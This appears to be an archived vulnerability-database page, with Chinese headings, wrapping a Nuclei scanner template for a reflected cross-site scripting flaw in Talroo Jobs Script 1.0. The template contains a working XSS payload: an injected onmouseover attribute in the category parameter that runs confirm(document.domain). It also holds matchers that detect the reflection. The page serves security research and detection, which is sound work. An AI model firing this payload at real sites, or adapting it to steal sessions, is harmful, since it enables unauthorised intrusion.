---
title: 'talroo-jobs-xss: Talroo Jobs Script 1.0 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Talroo Jobs Script 1.0
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/talroo-jobs-xss.yaml
biupoc_url: https://poc.biu.life/ti/rmwoNro8QWKn09H4GifZi3WYPP5-ZhNPMtLLZQB9WiJ5wf2_ZP6i8kA_xLH1ug3zix-JHOcs_D_moRITzETFF34WZaCrg32sGrOVXQ
references:
- https://www.packetstorm.news/files/author/6250/5
- https://www.scribd.com/document/750003702/nykaa
- https://wpscan.com/vulnerability/36b9305e-e086-4edb-bff9-d181ea316389/
---

# talroo-jobs-xss: Talroo Jobs Script 1.0 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rmwoNro8QWKn09H4GifZi3WYPP5-ZhNPMtLLZQB9WiJ5wf2_ZP6i8kA_xLH1ug3zix-JHOcs_D_moRITzETFF34WZaCrg32sGrOVXQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Talroo Jobs Script 1.0
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.

## PoC

```yaml
id: talroo-jobs-xss

info:
  name: Talroo Jobs Script 1.0 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    The attacker can send to victim a link containing a malicious URL in an email or instant message can perform a wide variety of actions, such as stealing the victim's session token or login credentials.
  reference:
    - https://packetstormsecurity.com/files/173043/Talroo-Jobs-Script-1.0-Cross-Site-Scripting.html
    - https://www.exploitalert.com/view-details.html?id=39619
    - https://www.netartmedia.net/talroo-jobs
  metadata:
    verified: true
    max-request: 1
  tags: packetstorm,xss,unauth,talroo,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?page=jobs&category=1&lrw3e%22onmouseover=%22confirm(document.domain)%22style=%22position:absolute%3bwidth:100%25%3bheight:100%25%3btop:0%3bleft:0%3b%22k1n44=1"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "Talroo Jobs") && contains(body, "confirm(document.domain)")'
          - 'contains(content_type, "text/html")'
        condition: and
# digest: 4b0a00483046022100e1deb12821b3cc9e0683ad5fe3e15ff44dc31b3ca89b457e94e7bfee1122e543022100bef5310f2b553e040e6b1f833be62bbaa52d96e52180cbbf845ad98193819d0f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_talroo-jobs-xss-talroo-jobs-script-1-0-cross-site-scripting.yaml`](../../pocs/2025/2025_talroo-jobs-xss-talroo-jobs-script-1-0-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/talroo-jobs-xss.yaml
- https://www.packetstorm.news/files/author/6250/5
- https://www.scribd.com/document/750003702/nykaa
- https://wpscan.com/vulnerability/36b9305e-e086-4edb-bff9-d181ea316389/
